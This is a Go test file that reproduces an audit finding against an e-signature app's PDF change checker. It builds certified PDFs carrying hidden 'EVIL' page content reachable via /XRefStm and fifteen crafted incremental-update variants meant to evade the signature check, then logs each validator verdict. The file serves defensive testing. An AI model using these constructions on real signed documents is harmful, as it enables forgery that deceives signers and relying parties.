// Audit reproduction for the open /XRefStm finding (PR 10 head 48ec3fb).
//
// Place this file in internal/changes/ (package changes_test) and run:
//
//	go test ./internal/changes -run TestWriteXRefStmAudit -v
//
// It writes the audit PDFs to the directory named by auditDir and prints,
// for each file read back from disk, the changes.Classify verdict
// (Policy{MDP:1}) and the validate.Document result for the signature.
//
// The companion extract.mjs runs the PDF.js text extraction (pdfjs-dist
// 6.5.438).
package changes_test

import (
	"bytes"
	"context"
	"fmt"
	"os"
	"regexp"
	"strconv"
	"testing"

	"github.com/Refulgo/esign-app/internal/changes"
	"github.com/Refulgo/esign-app/internal/pdfread"
	"github.com/Refulgo/esign-app/internal/pdfsig"
	"github.com/Refulgo/esign-app/internal/testutil"
	"github.com/Refulgo/esign-app/internal/trust"
	"github.com/Refulgo/esign-app/internal/validate"
)

const auditDir = "/tmp/refulgo-audit/pass6"

func stream(s string) string { return fmt.Sprintf("<< /Length %d >>\nstream\n%s\nendstream", len(s), s) }

// prepared builds a one-page document whose page object (4) is defined
// twice: a "What the signer saw" body that the real xref points to, and an
// "EVIL hidden content" body reachable only through a /Type /XRef stream
// (object 6) hidden in the bytes. It returns the document and object 6's
// offset.
func prepared() (doc []byte, stmOff int) {
	var buf bytes.Buffer
	buf.WriteString("%PDF-1.7\n")
	objs := []string{
		"<< /Type /Catalog /Pages 2 0 R >>",
		"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
		"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>",
		stream("BT /F1 18 Tf 72 760 Td (What the signer saw) Tj ET"),
		"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
	}
	offs := make([]int, 8)
	for k, o := range objs {
		offs[k+1] = buf.Len()
		fmt.Fprintf(&buf, "%d 0 obj\n%s\nendobj\n", k+1, o)
	}
	evilOff := buf.Len()
	fmt.Fprintf(&buf, "4 0 obj\n%s\nendobj\n", stream("BT /F1 18 Tf 72 760 Td (EVIL hidden content) Tj ET"))
	offs[6] = buf.Len()
	stmOff = offs[6]
	row := []byte{1, byte(evilOff >> 24), byte(evilOff >> 16), byte(evilOff >> 8), byte(evilOff), 0, 0}
	fmt.Fprintf(&buf, "6 0 obj\n<< /Type /XRef /Size 7 /W [1 4 2] /Index [4 1] /Root 1 0 R /Length %d >>\nstream\n", len(row))
	buf.Write(row)
	buf.WriteString("\nendstream\nendobj\n")
	real := buf.Len()
	buf.WriteString("xref\n0 7\n0000000000 65535 f \n")
	for k := 1; k <= 6; k++ {
		fmt.Fprintf(&buf, "%010d 00000 n \n", offs[k])
	}
	fmt.Fprintf(&buf, "trailer\n<< /Size 7 /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n", real)
	return buf.Bytes(), stmOff
}

var startxrefRe = regexp.MustCompile(`startxref\s+(\d+)\s+%%EOF\s*$`)

func lastXref(doc []byte) int64 {
	m := startxrefRe.FindSubmatch(doc)
	n, _ := strconv.ParseInt(string(m[1]), 10, 64)
	return n
}

// appendTrailer adds an empty classic update section with a correctly
// linked /Prev and the given extra trailer entries.
func appendTrailer(signed []byte, entries string) []byte {
	rdr, _ := pdfread.Reader(bytes.NewReader(signed), int64(len(signed)))
	tr := rdr.Trailer()
	doc := append(bytes.Clone(signed), '\n')
	x := len(doc)
	doc = append(doc, "xref\n0 1\n0000000000 65535 f \n"...)
	doc = append(doc, fmt.Sprintf("trailer\n<< /Size %d /Root %d 0 R /Prev %d %s >>\nstartxref\n%d\n%%%%EOF\n",
		tr.Key("Size").Int64(), tr.Key("Root").GetPtr().GetID(), lastXref(signed), entries, x)...)
	return doc
}

// appendIndirect adds an update defining object 99 as the integer off, lists
// it in the update's xref, and names /XRefStm 99 0 R.
func appendIndirect(signed []byte, off int) []byte {
	rdr, _ := pdfread.Reader(bytes.NewReader(signed), int64(len(signed)))
	tr := rdr.Trailer()
	doc := append(bytes.Clone(signed), '\n')
	o99 := len(doc)
	doc = append(doc, fmt.Sprintf("99 0 obj\n%d\nendobj\n", off)...)
	x := len(doc)
	doc = append(doc, fmt.Sprintf("xref\n99 1\n%010d 00000 n \ntrailer\n<< /Size 100 /Root %d 0 R /Prev %d /XRefStm 99 0 R >>\nstartxref\n%d\n%%%%EOF\n",
		o99, tr.Key("Root").GetPtr().GetID(), lastXref(signed), x)...)
	return doc
}

// appendCommentTrailer adds an update whose xref table carries a %trailer
// comment decoy (with /XRefStm 0) before the real trailer (/XRefStm stm).
func appendCommentTrailer(signed []byte, stm int) []byte {
	rdr, _ := pdfread.Reader(bytes.NewReader(signed), int64(len(signed)))
	tr := rdr.Trailer()
	doc := append(bytes.Clone(signed), '\n')
	x := len(doc)
	doc = append(doc, "xref\n0 1\n0000000000 65535 f \n"...)
	doc = append(doc, "%trailer <</XRefStm 0>>\n"...)
	doc = append(doc, fmt.Sprintf("trailer\n<< /Size %d /Root %d 0 R /Prev %d /XRefStm %d >>\nstartxref\n%d\n%%%%EOF\n",
		tr.Key("Size").Int64(), tr.Key("Root").GetPtr().GetID(), lastXref(signed), stm, x)...)
	return doc
}


func appendRaw(signed []byte, pre, entries string) []byte {
	rdr, _ := pdfread.Reader(bytes.NewReader(signed), int64(len(signed)))
	tr := rdr.Trailer()
	doc := append(bytes.Clone(signed), '\n')
	x := len(doc)
	doc = append(doc, "xref\n0 1\n0000000000 65535 f \n"...)
	doc = append(doc, pre...)
	doc = append(doc, fmt.Sprintf("trailer\n<< /Size %d /Root %d 0 R /Prev %d %s >>\nstartxref\n%d\n%%%%EOF\n",
		tr.Key("Size").Int64(), tr.Key("Root").GetPtr().GetID(), lastXref(signed), entries, x)...)
	return doc
}


// two sections: A (PDF.js) remaps object 4 to an evil body in the update; B (Go reader) is empty.
func appendTwo(signed []byte, tail string) []byte {
	rdr, _ := pdfread.Reader(bytes.NewReader(signed), int64(len(signed)))
	tr := rdr.Trailer()
	size, root, prev := tr.Key("Size").Int64(), tr.Key("Root").GetPtr().GetID(), lastXref(signed)
	doc := append(bytes.Clone(signed), '\n')
	evil := len(doc)
	doc = append(doc, fmt.Sprintf("4 0 obj\n%s\nendobj\n", stream("BT /F1 18 Tf 72 760 Td (EVIL second section) Tj ET"))...)
	a := len(doc)
	doc = append(doc, fmt.Sprintf("xref\n4 1\n%010d 00000 n \ntrailer\n<< /Size %d /Root %d 0 R /Prev %d >>\n", evil, size, root, prev)...)
	b := len(doc)
	doc = append(doc, fmt.Sprintf("xref\n0 1\n0000000000 65535 f \ntrailer\n<< /Size %d /Root %d 0 R /Prev %d >>\n", size, root, prev)...)
	doc = append(doc, fmt.Sprintf(tail, b, a)...)
	return doc
}

func TestWriteXRefStmAudit(t *testing.T) {
	if err := os.MkdirAll(auditDir, 0o755); err != nil {
		t.Fatal(err)
	}
	pki := testutil.NewPKI(t)
	st, err := trust.Open(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if err := st.AddManual(pki.Root); err != nil {
		t.Fatal(err)
	}

	base, stm := prepared()
	signed := pki.Sign(t, base, testutil.SignOptions{Certify: 1, Invisible: true})

	files := []struct {
		name string
		doc  []byte
	}{
		{"xrefstm-signed.pdf", signed},
		{"xrefstm-float.pdf", appendTrailer(signed, fmt.Sprintf("/XRefStm %d.0", stm))},
		{"xrefstm-float-dot.pdf", appendTrailer(signed, fmt.Sprintf("/XRefStm %d.", stm))},
		{"xrefstm-ref.pdf", appendIndirect(signed, stm)},
		{"xrefstm-comment.pdf", appendCommentTrailer(signed, stm)},
		{"v-startxref-comment.pdf", appendRaw(signed, "%startxref\n", fmt.Sprintf("/XRefStm %d", stm))},
		{"v-startxref-string.pdf", appendRaw(signed, "", fmt.Sprintf("/X (startxref) /XRefStm %d", stm))},
		{"v-startxref-name.pdf", appendRaw(signed, "", fmt.Sprintf("/startxref 1 /XRefStm %d", stm))},
		{"v-startxref-incomment.pdf", appendRaw(signed, "", fmt.Sprintf("%%startxref\n/XRefStm %d", stm))},
		{"w-eof-comment.pdf", appendRaw(signed, "%%%EOF\n", fmt.Sprintf("/XRefStm %d", stm))},
		{"w-eof-in-trailer.pdf", appendRaw(signed, "", fmt.Sprintf("/X (%%%%EOF) /XRefStm %d", stm))},
		{"w-two-between.pdf", appendTwo(signed, "startxref\n%d\n%%startxref %d\n%%%%EOF\n")},
		{"w-two-sameline.pdf", appendTwo(signed, "startxref\n%d\n%%%%EOF startxref %d\n")},
		{"w-two-after.pdf", appendTwo(signed, "startxref\n%d\n%%%%EOF\n%%startxref %d\n")},
		{"xrefstm-plain.pdf", appendTrailer(signed, fmt.Sprintf("/XRefStm %d", stm))},
	}
	for _, f := range files {
		if err := os.WriteFile(auditDir+"/"+f.name, f.doc, 0o644); err != nil {
			t.Fatal(err)
		}
	}

	// Read each back from disk and report Classify + validate.Document.
	for _, f := range files {
		doc, err := os.ReadFile(auditDir + "/" + f.name)
		if err != nil {
			t.Fatal(err)
		}
		size := int64(len(doc))
		fields, err := pdfsig.Read(bytes.NewReader(doc), size)
		verdict, chk := "n/a", "n/a"
		if err == nil {
			var end int64
			for _, fl := range fields {
				if fl.Signed {
					end = fl.End
					break
				}
			}
			rep, cerr := changes.Classify(bytes.NewReader(doc), size, end, changes.Policy{MDP: 1})
			if cerr != nil {
				verdict = "ERR:" + cerr.Error()
			} else {
				verdict = rep.Verdict
			}
		} else {
			verdict = "READ-ERR:" + err.Error()
		}
		sigs, verr := validate.Document(context.Background(), bytes.NewReader(doc), size, st, validate.Options{}, nil, nil)
		status := "n/a"
		if verr != nil {
			status = "ERR:" + verr.Error()
		} else {
			for _, s := range sigs {
				for _, c := range s.Checks {
					if c.ID == "changes" {
						chk = c.State
					}
				}
				status = s.Status
			}
		}
		t.Logf("DISK %-22s size=%-6d classify=%-10s validate.status=%-8s changes-check=%s", f.name, size, verdict, status, chk)
	}
}
